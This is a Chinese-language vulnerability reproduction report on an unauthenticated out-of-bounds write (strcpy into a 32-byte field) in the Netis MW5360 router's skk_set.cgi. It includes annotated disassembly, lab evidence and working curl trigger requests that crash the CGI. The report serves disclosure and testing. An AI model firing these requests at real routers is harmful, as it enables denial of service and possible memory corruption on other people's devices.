# VULN-mw5360-23-oobw-urlfilter-comment —— Netis MW5360 V1.0.1.7563 skk_set.cgi urlFilterList/comment 越界写（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Netis Systems MW5360 4G LTE Router，固件 V1.0.1.7563（镜像 digest：
  `sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`）
- 漏洞组件：`/bin/netis.cgi`（MIPS32-LE，boa 对 `/cgi-bin/*.cgi` 一律 exec 它）→
  `/cgi-bin/skk_set.cgi` → `skk_set` 0x419790 → `loop_set` 0x4193b4 →
  `CGI_SET_FUNC_MAP`（0x43b2a0，20 字节表项）第 35 项 `urlFilterList`（0x43b570，f1..f4 全 0）
  → `setTblList` 0x41653c → `loop_setTbl` 0x41552c（table = `mib_table` 0x43d5d8，
  record = `pMib`，即 `*(u32*)0x43b8e0`）的 type 16 分支
- 类型：越界写（CWE-787 / CWE-120）——`loop_setTbl` 的 Base64 字符串分支把
  `Base64decode` 出来的 `comment`（或 `url`）用**无长度检查的 `strcpy`** 写进 `pMib` MIB 记录里
  固定大小的字段。`comment` 字段只有 32 字节（0x20）
- 触发：未认证 `POST /cgi-bin/skk_set.cgi`，表单
  `mode_name=skk_set&app=url_filter&wl_link=0&urlFilterList=add&urlFilterList_set=add&url=...&day=...&time=...&comment=...`
  其中 `comment` 为超长 base64
  （`mode_name` 走 `skk_set`，`urlFilterList` 在 `CGI_SET_FUNC_MAP` 命中后走
  `setTblList`→`loop_setTbl`；本 PoC 不发 `wl_idx`，只走 `mib_table` 那一次调用）
- 与同固件其他条目的区别：
  - 不是 `CVE-2026-152159`（那条是 `loop_setTbl` 的 IP 地址分支 0x415f8c 把 form 值
    `strcpy` 进 0x100 字节栈缓冲 `$fp+0x40`）；本条的栈缓冲没有越界（244 字节 < 0x100），
    越界发生在**栈缓冲之后那次 `strcpy(record+offset, $fp+0x40)` 的目标**——`pMib` 里的
    32 字节 MIB 字段
  - 不是 VULN-mw5360-06 / 22（`portfw_check` 的栈缓冲溢出），也不是 VULN-mw5360-07/08/09
    （`QuickAfter`/`login`/`rep_check` 的 `Base64decode` 栈缓冲）
- 可观察现象（对照 → 触发）：
  - 对照 1：`comment` = base64("ok")（解码 2 字节）→ HTTP 200 `["SUCCESS"]`，
    `/var/log/boa.log` 无 segv 记录
  - 对照 2：`comment` = `"A"*320`（合法 base64，解码为 240 个 0x00）→ HTTP 200 `["SUCCESS"]`，
    无 segv。这两个输入的 base64 长度一样（320 字符）、`Base64decode` 写进同一 0x100 栈缓冲的
    字节数一样（240），结果却不崩——因为 240 个 NUL 让随后的 `strcpy` 只拷贝一个空串。
    这证明越界来自「解码结果做 C 字符串 `strcpy`」，不是 `Base64decode` 本身
  - 触发：`comment` = base64("I"*240)（320 个 base64 字符，解码 240 字节 `0x49`）→
    HTTP 200 且 **body 为空**（CGI 在打印状态字之前就崩死），`/var/log/boa.log` 新增
    `./skk_set.cgi(segv_handler+0x40)[0x4071d0]`（二进制自带 segv_handler 0x407190 捕获 SIGSEGV）
  - 崩后：下一条 `skk_set.cgi` 请求 → `["LOCK"]`（死掉的 CGI 留下的全局锁文件）
  - 仍活：`GET /login.html` → 200（boa 本身没死，只死 CGI 子进程）
- 证据（本目录）：
  - `evidence/VULN-mw5360-23-oobw-urlfilter-comment.pcap` —— 94 帧真实抓包（sha256
    `bf3cb8d4bc9d3a94d46ecba7dc691a4759fe7fd808c908757a9488844d5737c0`）
  - `poc/vuln-mw5360-23-oobw-urlfilter-comment.py` —— 可独立运行的 PoC，末行
    `REPRO_VERDICT: PASS ...`
  - 本报告

CVSS 3.1（按实测：未认证可触发、单次稳定崩掉 CGI 子进程）：
`AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` = **7.5（High）**
（说明：只计「稳定崩溃」的 A:H；越界写可观测地改写出 `urlFilterList` 记录里的
`rule`/`url`/`day`/`time` 等字段（见 §5.3），但未证控制流，故不按 C/I 计分也不声称 RCE，见 §7。）

## 2. 前置条件与边界

- 不需要任何 Cookie：`/cgi-bin/skk_set.cgi` 在出厂默认 MIB 态被 `IGD_GetCgiHandler` 0x407900
  的旁路放行（flags=1 表项；`skk_get.cgi` 返回 `"login_flag":"0"`，PoC 请求前先确认）。
- 必须在**全新容器（出厂默认态）**上跑：POST 之前不能有成功过的 `skk_set`（会留锁文件）。
- 触发所需的字段：`mode_name=skk_set&app=url_filter&wl_link=0&urlFilterList=add&
  urlFilterList_set=add&url=base64('abc')&day=1,2,3,4,5,6,7&time=0,0,23,59&comment=base64('I'*240)`。
  不发 `wl_idx`：`setTblList` 里 `get_form_value(params,"wl_idx")` 返回空时跳过带
  `mib_wlan_table` 的那次 `loop_setTbl`，只走 `mib_table` + `pMib` 这一路（0x4165f0..0x416618）。
- 判定不靠 HTTP 状态码：对照与触发都是 HTTP 200；区别是 body 是否为空和 boa.log 里的
  segv_handler 行。
- 实测越界边界（另起全新容器逐长度探，不属本次抓包运行）：
  - 解码 ≤ 32 字节 → `["SUCCESS"]`，无可见破坏（`comment` 字段刚好 32 字节）
  - 解码 33 字节 → 仍 `["SUCCESS"]`，但 `skk_get.cgi` 读回的 `urlFilterList` JSON 里
    紧随其后的 `rule` 字段变成 `"73"`（0x49 = 'I'）——越界写的第一手证据（见 §5.3）
  - 解码 170 字节 → 读回 `day`/`time` 变成 `0x4949` 一类的垃圾值
  - 解码 175..220 字节 → CGI 崩掉：HTTP 200 空 body，boa.log 记
    `qemu: uncaught target signal 11 (Segmentation fault) - core dumped`（没有 segv_handler 行）
  - 解码 230 / 240 / 250 字节 → CGI 崩掉且 boa.log 记 segv_handler 行
  - 另一字段 `url` 同一分支：`comment=base64("ok")` 且 `url=base64("I"*240)` →
    HTTP 200 空 body + `qemu: uncaught target signal 11`，同样能崩
- 只测了 `urlFilterList=add` 这一路，没穷举 `mod/del` 或其它走同一 `mib_table` 描述符的字段。

## 3. 复现环境

- 镜像：tag `netis-mw5360:1.0.1.7563`（`docker images` 自发现），digest
  `sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`
- 固件：厂商 `/bin/netis.cgi.mips`（rootfs 原样入镜像，未改动），MIPS32-LE/uClibc，
  qemu-mipsel-static 11.1.2
- 容器：`docker run -itdP --name mw5360_stkof2_v23 $IMG`（只发布 80/tcp；
  本轮 `0.0.0.0:56417->80/tcp`，由 `docker port` 现查）
- 观测：`docker exec mw5360_stkof2_v23 /hostbin/busybox sh -c 'cat /var/log/boa.log'`
  （镜像只发布 80/tcp；PoC 用 `docker ps` 按端口反查容器名）
- 抓包：宿主机 `lo0`，filter `tcp port 56417`；PoC 走 127.0.0.1 且禁用 HTTP 代理

## 4. 复现步骤（可重跑）

```bash
KIT=/Users/xuan/SEC/yixuan_skills/vul/kit
# 0) 本机 macOS 的垫片（kit 需要 GNU timeout）
export PATH=/Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563_build/work/bin:$PATH

# 1) 起一个全新容器（基线要求：boa.log 里没有 segv，/tmp/lock_all.lock 不存在）
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E 'netis-mw5360:1\.0\.1\.7563$' | head -1)
docker run -itdP --name mw5360_stkof2_v23 "$IMG"
PORT=$(docker port mw5360_stkof2_v23 80/tcp | sed 's/.*://')
# 等 /login.html 返回 200

# 2) 一体化抓包 + 严格验证
cd /Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-23-oobw-urlfilter-comment.py \
    --target http://127.0.0.1:$PORT --cve VULN-mw5360-23-oobw-urlfilter-comment \
    --iface lo0 --capture-port $PORT --max-secs 60 --json

# 3) 回写 MANIFEST（换新容器，沿用已抓到 PCAP 的 nonce）
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-23-oobw-urlfilter-comment.py \
    --target http://127.0.0.1:$PORT2 --cve VULN-mw5360-23-oobw-urlfilter-comment \
    --nonce RV-3c81f6f37ba3e2ff892aef3e --update-manifest
```

手工最小复现（curl）：

```bash
C=$(python3 -c "import base64;print(base64.b64encode(b'I'*240).decode())")
OK=$(python3 -c "import base64;print(base64.b64encode(b'ok').decode())")
U=$(python3 -c "import base64;print(base64.b64encode(b'abc').decode())")
# 对照（应 ["SUCCESS"]）
curl -sS --noproxy '*' -X POST "http://127.0.0.1:$PORT/cgi-bin/skk_set.cgi" \
  --data-binary "mode_name=skk_set&app=url_filter&wl_link=0&urlFilterList=add&urlFilterList_set=add&url=$U&day=1,2,3,4,5,6,7&time=0,0,23,59&comment=$OK"
# 触发（HTTP 200 空 body）
curl -sS --noproxy '*' -X POST "http://127.0.0.1:$PORT/cgi-bin/skk_set.cgi" \
  --data-binary "mode_name=skk_set&app=url_filter&wl_link=0&urlFilterList=add&urlFilterList_set=add&url=$U&day=1,2,3,4,5,6,7&time=0,0,23,59&comment=$C"
docker exec mw5360_stkof2_v23 /hostbin/busybox sh -c 'tail -2 /var/log/boa.log'
#   -> ./skk_set.cgi(segv_handler+0x40)[0x4071d0]
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-mw5360-23-oobw-urlfilter-comment.pcap`；帧数 **94**；36172 字节；
  sha256 `bf3cb8d4bc9d3a94d46ecba7dc691a4759fe7fd808c908757a9488844d5737c0`
- nonce：`RV-3c81f6f37ba3e2ff892aef3e`（`MANIFEST.json` 的 `nonce`；PCAP 原始字节出现 **6** 次
  = 本次 6 个 HTTP 请求的 `X-Repro-Nonce` 头，证明抓包来自这次运行）
- 抓包元数据：`evidence/MAP.tsv`（file / sha256 / 94 / lo0 / `tcp port 56417`）
- 逐流摘要（`tshark -r ... -d tcp.port==56417,http -Y http -T fields -e frame.number
  -e http.request.method -e http.request.uri -e http.response.code`）：

| frame | 内容 |
|---|---|
| 5 / 23 | `GET /cgi-bin/skk_get.cgi?...routerState` → 200（未登录 `login_flag=0`） |
| 32 / 37 | `POST /cgi-bin/skk_set.cgi`（对照 1，`comment`=base64("ok")）→ 200，`["SUCCESS"]` |
| 46 / 51 | `POST /cgi-bin/skk_set.cgi`（对照 2，`comment`=`"A"*320`=240 个 NUL）→ 200，`["SUCCESS"]` |
| 60 / 64 | `POST /cgi-bin/skk_set.cgi`（触发，`comment`=base64("I"*240)）→ 200，body **为空** |
| 74 / 79 | `POST /cgi-bin/skk_set.cgi`（崩后）→ 200，`["LOCK"]` |
| 87 / 89 | `GET /login.html` → 200（boa 仍在） |

### 5.2 关键响应 / 日志

PoC 在验证运行中的输出（`repro-verify.sh --update-manifest` 的运行，同一 PoC、同一 nonce）：

```
[PASS] baseline: boa.log has no segv_handler line: segv_count=0
[PASS] unauthenticated context: skk_get routerState login_flag=0 (no cookie sent): HTTP 200 login_flag=0
[PASS] control: comment=base64('ok') -> ["SUCCESS"]: HTTP 200 body='["SUCCESS"]'
[PASS] control: short comment adds no segv_handler to boa.log: segv_count 0->0
[PASS] control: comment='A'*320 (decodes to 240 NUL bytes) -> ["SUCCESS"] (decoded NULs truncate the strcpy): HTTP 200 body='["SUCCESS"]'
[PASS] control: NUL-decoding payload adds no segv_handler to boa.log: segv_count 0->0
[PASS] trigger: comment=base64('I'*240) does not return ["SUCCESS"] (CGI dies mid-request): HTTP 200 body=''
[PASS] trigger: boa.log records skk_set.cgi segv_handler (SIGSEGV): segv_count 0->1 tail= | ./skk_set.cgi(segv_handler+0x40)[0x4071d0]
[PASS] post-crash: next skk_set.cgi request returns ["LOCK"]: HTTP 200 body='["LOCK"]'
[PASS] boa still serving /login.html (only the CGI dies): HTTP 200
REPRO_VERDICT: PASS unauthenticated POST /cgi-bin/skk_set.cgi urlFilterList=add comment=base64('I'*240) ...
```

崩溃后容器内确认：`/var/log/boa.log` 末尾为 `./skk_set.cgi(segv_handler+0x40)[0x4071d0]`；
boa 仍在服务 `/login.html`（200）。

静态依据（`/bin/netis.cgi.mips`，基址 0x400000，符号来自 .dynsym）：

- `skk_set` 0x419790 → `loop_set` 0x4193b4 遍历 `CGI_SET_FUNC_MAP` 0x43b2a0（20 字节表项）；
  第 35 项 `urlFilterList`（0x43b570）f1..f4 全为 0 → `loop_set` 落进 `setTblList` 0x41653c
  （0x419594 `jal setTblList`）。
- `setTblList` 0x41653c：
  - 0x416560 `get_form_value(params,"wl_idx")`（0x427b10）——本 PoC 不带 `wl_idx` →
    0x41657c `beqz` 跳过 0x416584..0x4165ec 那一段（它本该用 `mib_wlan_table` 0x43b904 与
    `pMib+0x62c9+n*2968`）
  - 0x4165f0..0x416618：`loop_setTbl(params, entry, 0x43d5d8 /* mib_table */, *(u32*)0x43b8e0 /* pMib */)`
    （`lui t8,0x44; lw t8,-0x4720(t8)` 读的就是符号 `pMib` 0x43b8e0；0x43d5d8 是 `mib_table`）
- `loop_setTbl` 0x41552c 帧 0x1d8：
  - 0x415550–0x415564：`memset($fp+0x40, 0, 0x100)` —— 0x100 字节栈缓冲
  - 每条 0x44 字节表项：name@+4、funcs@+0x10、type@+0x2c、offset@+0x30、size@+0x38、
    stride@+0x3a、sub@+0x3c（读法见 0x4155a0 / 0x4155d8 / 0x415e48）
  - type < 0x12 时走跳表 0x427ac8（0x415e3c..0x415e50）；`comment`/`url` 的 type = 16 →
    分支入口 0x416020：

```
00416020  addiu t8, $fp, 0x40
00416024  move  a0, t8
00416028  lw    a1, 0x34($fp)     ; form 值（comment / url）
0041602c  jal   Base64decode      ; PLT 0x42a370；解码结果写 $fp+0x40，不查长度
00416030  nop
...
0041604c  lw    t8, 0x30(t8)      ; descriptor.offset
00416050  lw    v0, 0x1e4($fp)    ; pMib (record)
00416054  addu  v0, v0, t8
00416058  addiu t8, $fp, 0x40
0041605c  move  a0, v0
00416060  move  a1, t8
00416064  jal   strcpy            ; 无长度检查：decoded → pMib + offset
```

  - 0x4155d8 处 `lw t8,0x2c(entry); sltiu t8,t8,0x12` 保证只有 type<0x12 进跳表；
    `type==16` 是 Base64 字符串类型
- `Base64decode` 在 `libapmib.so`（vaddr 0x193fc，412 字节）：按 table 扫到非法字符为长度，
  逐 4 字符写 3 字节，最后 `sb zero,($a0)` 补 NUL。它写出的长度就是解码长度 + 1——
  240+1 字节 < 0x100，**栈缓冲本身不越界**。
- getter 侧的旁证（`loop_getTbl` 0x410f28，type 16 分支 0x411650）：
  `Base64encode($fp+0x40, record+offset, strlen(record+offset))`
  → 所以 `skk_get.cgi?app=url_filter` 读回的 `urlFilterList[].comment` 是 MIB 字段的
  base64；字段被越界改写的字节会原样出现在 JSON 里。

### 5.3 越界写的第一手观测（旁路探针，不属本次抓包）

用 `skk_get.cgi?mode_name=skk_get&wl_link=0&app=url_filter` 读回（新鲜容器、单次 add）：

| 解码 comment 长度 | POST 响应 | 读回 `comment`/`rule`/`url` |
|---|---|---|
| 32 字节 | `["SUCCESS"]` | `comment` = 32 个 `'I'`，`rule` = `0`（未越界） |
| 33 字节 | `["SUCCESS"]` | `comment` = 33 个 `'I'`，**`rule` = `73`（0x49 = 'I'）** |
| 100 字节 | `["SUCCESS"]` | `comment` 前 33 个 `'I'` + `url` 被覆盖成 `'I'` 串（`url` 的 base64 解码长度 67） |
| 170 字节 | `["SUCCESS"]` | `day` = `18761`（0x4949），`time` = `312:41-312:41` |
| 175..220 字节 | 200 空 body | 崩：`qemu: uncaught target signal 11` |
| 230/240/250 字节 | 200 空 body | 崩 + segv_handler 行 |

- 33 字节那条说明：`comment` 字段就是 32 字节，下一个字段 `rule` 紧贴在 comment+32，
  被 `strcpy` 的 `'I'`（0x49=73）盖掉 → **越界写在 skk_get 的 JSON 里直接可观测**。
- 175 字节崩溃那次的 qemu 日志（`qemu-mipsel-static -d in_asm`，`-strace` 给出 libc 装载基址
  0x2b365000）：最后一段 guest 基本块在 0x2b38e6e8..0x2b38ea64，即 `libc+0x296e8`，落在
  `libc.so.0` 的 **malloc**（0x29570..0x29f74）里 → 越界写把后面 malloc 用的内存改坏了。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 基线 | 无请求 | boa.log 无 segv | segv_count=0 |
| 未登录态 | `GET skk_get.cgi?...routerState` | `login_flag=0` | `login_flag=0` |
| 对照 1 | `comment`=base64("ok") | 200 `["SUCCESS"]`、无崩溃 | 200 `["SUCCESS"]`、segv_count 仍 0 |
| 对照 2 | `comment`=`"A"*320`（240 个 NUL） | 200 `["SUCCESS"]`、无崩溃 | 200 `["SUCCESS"]`、segv_count 仍 0 |
| 触发 | `comment`=base64("I"*240) | CGI 崩掉：空 body | 200、空 body |
| 触发证据 | 读 `/var/log/boa.log` | 出现 skk_set 的 segv_handler 行 | `./skk_set.cgi(segv_handler+0x40)[0x4071d0]` |
| 崩溃后状态 | 再发一次普通 skk_set | `["LOCK"]`（锁文件残留） | `["LOCK"]` |
| 服务存活 | `GET /login.html` | 200 | 200 |

判定：同时满足「对照不崩 + 触发稳定 SIGSEGV（日志有 segv_handler 行）+ 崩溃后状态翻转」
→ PASS（`repro-verify.sh` 严格判读，PCAP 含本次 nonce）。

## 7. 没测 / 未成功的部分（如实边界）

- **RCE 未验证**：越界写改的是 `pMib` 里的 MIB 字段（见 §5.3 的 `rule`/`day`/`time`），
  实测只到「崩掉 CGI」；未构造可控执行流，故 CVSS 只按 A:H 记 7.5。
- **未测真实设备**：只在本 Docker lab（qemu-mipsel-static 11.1.2）上验证。
- **未测认证态**：验证的是出厂默认 MIB、无 Cookie 的请求。
- **未穷举入口**：只测 `urlFilterList=add`；`mod/del` 等其它取值、其它走 `mib_table`
  的字段本 PoC 没测。
- **`url` 字段只做了定性确认**：`url=base64("I"*240)` 能崩（qemu uncaught，无 segv_handler 行），
  但其字段尺寸/边界未单独标定；本 PoC 的触发器只用 `comment`。
- **未标定 `pMib` 内部偏移**：`mib_table` 0x43d5d8 是 BSS 里的描述符表（运行时填充），
  静态数据文件里没有它的内容；`comment` 字段的 offset 值由行为（§5.3 的 32 字节边界）反推，
  没有直接读出 descriptor。
- **崩溃形态随长度不同**：175..220 字节是 `qemu: uncaught target signal 11`（没有 segv_handler
  行），230+ 才有 segv_handler 行；两种都算该越界写的崩溃表现，PoC 取 240 字节跑有日志的那种。
- **`skk_get.cgi` 读回里 `day`/`time` 的显示在基线（未越界）时也是 `"1"` 和
  `"00:00-578:09"`**（疑似该字段的 JSON 输出本身如此），不属本次越界写的效果。

## 8. 参考

- 静态工具：`agents/main_lead/dis2.py`（带符号注释的 MIPS32-LE 反汇编）与 `netis.cgi.dis`
- `libapmib.so` 的符号：`Base64decode` 0x193fc、`Base64encode` 0x195b8
- 同固件其他交付：`REPORT-CVE-2026-152159.md`（loop_setTbl 的 IP 分支栈缓冲溢出）、
  `REPORT-VULN-mw5360-06-stkof-portfwcheck-ipaddr.md` /
  `REPORT-VULN-mw5360-22-stkof-portfwcheck-comment.md`（portfw_check 栈缓冲溢出）
